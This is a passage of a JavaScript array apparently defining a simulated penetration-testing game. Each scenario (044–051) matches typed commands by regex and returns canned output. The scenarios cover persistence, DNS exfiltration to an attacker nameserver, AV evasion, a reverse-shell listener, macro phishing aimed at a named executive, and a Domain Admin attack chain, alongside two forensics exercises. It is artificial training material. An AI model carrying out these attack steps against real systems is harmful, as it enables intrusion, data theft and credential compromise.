  { num:"044", category:"PostEx", name:"Windows Scheduled Task Persistence", target:"SYSTEM on 10.10.10.40", difficulty:"medium",
    brief:"Install a stealthy scheduled task.",
    objectives:[{id:"task",text:"Create a hidden task with schtasks"}],
    commands:[
      {match:/^schtasks\s+\/create/i,completes:"task",output:[
        "SUCCESS: 'MicrosoftEdgeUpdateTaskMachineUpdate' created.",
        "[+] Triggers on user logon, runs as SYSTEM, hidden."]}]},

  { num:"045", category:"PostEx", name:"Data Exfil Over DNS", target:"compromised internal host", difficulty:"hard",
    brief:"Exfil 10MB of customer data over DNS to bypass egress filtering.",
    objectives:[{id:"encode",text:"Base32-chunk the data"},
                {id:"exfil",text:"Send via dig to attacker-controlled NS"}],
    commands:[
      {match:/^(base32|xxd).*chunk/,completes:"encode",output:[
        "[+] 10485760 bytes encoded into 16384 chunks."]},
      {match:/^for.*dig.*attacker/i,completes:"exfil",output:[
        "[+] Tunnelled 10MB via 16k DNS A queries.",
        "[+] Attacker NS reassembled file: customers.db"]}]},

  { num:"046", category:"Evasion", name:"AV Bypass via Shellcode XOR", target:"Defender enabled host", difficulty:"hard",
    brief:"Encrypt shellcode to bypass static signatures.",
    objectives:[{id:"xor",text:"XOR-encode the shellcode"},
                {id:"loader",text:"Compile and run a loader"}],
    commands:[
      {match:/^python.*xor/,completes:"xor",output:[
        "[+] payload.bin encoded with key 0x5A (732 bytes)"]},
      {match:/^(gcc|cl|x86_64-w64).*loader/,completes:"loader",output:[
        "[+] loader.exe built (84KB)","[+] Defender real-time scan: CLEAN",
        "[+] Beacon checked in on 10.10.14.7:443"]}]},

  { num:"047", category:"Forensics", name:"Memory Dump Triage", target:"victim.mem", difficulty:"medium",
    brief:"Investigate a Windows memory dump for malware.",
    objectives:[{id:"imageinfo",text:"Run volatility imageinfo"},
                {id:"pslist",text:"List processes and find anomalies"}],
    commands:[
      {match:/^vol(\.py)?.*imageinfo/,completes:"imageinfo",output:["Suggested Profile: Win10x64_19041"]},
      {match:/^vol(\.py)?.*pslist/,completes:"pslist",output:[
        "PID    PPID   ImageFileName",
        "1840   732    powershell.exe   (cmdline: -enc ZQBuAGMA...)",
        "1842   1840   svchost.exe      (suspicious parent powershell.exe)",
        "[!] Possible C2: svchost.exe spawned by powershell -enc."]}]},

  { num:"048", category:"Forensics", name:"PCAP Analysis", target:"intrusion.pcap", difficulty:"medium",
    brief:"Find the data exfiltration in a packet capture.",
    objectives:[{id:"stats",text:"Run tshark conv statistics"},
                {id:"extract",text:"Extract a suspicious file"}],
    commands:[
      {match:/^tshark.*conv/,completes:"stats",output:[
        "10.10.10.20 <-> 185.99.42.17  : 17,322 packets / 9.8 MB outbound",
        "[+] Top talker matches known APT C2 infra."]},
      {match:/^tshark.*export/,completes:"extract",output:[
        "Exported: HTTP_object_42_customers.zip (9.5MB)",
        "[+] Same hash as megacorp /var/backups/customers.db"]}]},

  { num:"049", category:"RedTeam", name:"C2 Listener Setup", target:"attacker box 10.10.14.7", difficulty:"easy",
    brief:"Stand up a reverse-shell listener and catch a beacon.",
    objectives:[{id:"listen",text:"Start an nc listener on 4444"},
                {id:"catch",text:"Catch the incoming shell"}],
    commands:[
      {match:/^(nc|ncat|rlwrap)\s+.*-l.*4444/,completes:"listen",output:["listening on [any] 4444 ..."]},
      {match:/^(id|whoami)/,completes:"catch",output:[
        "[+] connect to [10.10.14.7] from victim [10.10.10.40] 49873",
        "Microsoft Windows [Version 10.0.17763.1234]","C:\\Users\\jmiller>"]}]},

  { num:"050", category:"RedTeam", name:"Phishing Payload Crafting", target:"spear-phish to ceo.thompson@megacorp.local", difficulty:"medium",
    brief:"Build a macro-enabled doc that drops a stager.",
    objectives:[{id:"build",text:"Generate the macro payload with msfvenom"},
                {id:"embed",text:"Embed in invoice.docm"}],
    commands:[
      {match:/^msfvenom/,completes:"build",output:[
        "Payload size: 893 bytes","Final size of vba file: 12,318 bytes"]},
      {match:/^(python|libreoffice).*docm/,completes:"embed",output:[
        "[+] invoice.docm built (244KB). AutoOpen macro set.",
        "[+] Sent to ceo.thompson@megacorp.local via attacker SMTP."]}]},

  { num:"051", category:"Capstone", name:"MegaCorp Full Chain", target:"external -> DA", difficulty:"insane",
    brief:"Chain OSINT -> initial access -> AD -> Domain Admin. The full MegaCorp campaign.",
    objectives:[{id:"recon",text:"Recon the perimeter"},
                {id:"foothold",text:"Get a foothold via phish or web"},
                {id:"ad",text:"Enumerate AD"},
                {id:"da",text:"Achieve Domain Admin"}],
    commands:[
      {match:/^nmap.*-sV.*megacorp/,completes:"recon",output:["[+] OWA + VPN + Citrix exposed."]},
      {match:/^(hydra|netexec|cme).*owa|spray/i,completes:"foothold",output:[
        "[+] Valid: jmiller / Summer2024! (OWA / VPN reuse)"]},
      {match:/^(bloodhound|GetUserSPNs|netexec.*ldap)/i,completes:"ad",output:[
        "[+] Kerberoasted svc_sql -> cracked Summer2023!",
        "[+] svc_sql -> AddMember on 'IT Support' -> nested admin path."]},
      {match:/^(secretsdump|mimikatz|ticketer).*krbtgt|golden/i,completes:"da",output:[
        "[+] DCSync executed. krbtgt hash captured.",
        "[+] Golden ticket forged. Domain Admin persistence achieved.",
        "[+] CAMPAIGN COMPLETE. House always wins."]}]},
];
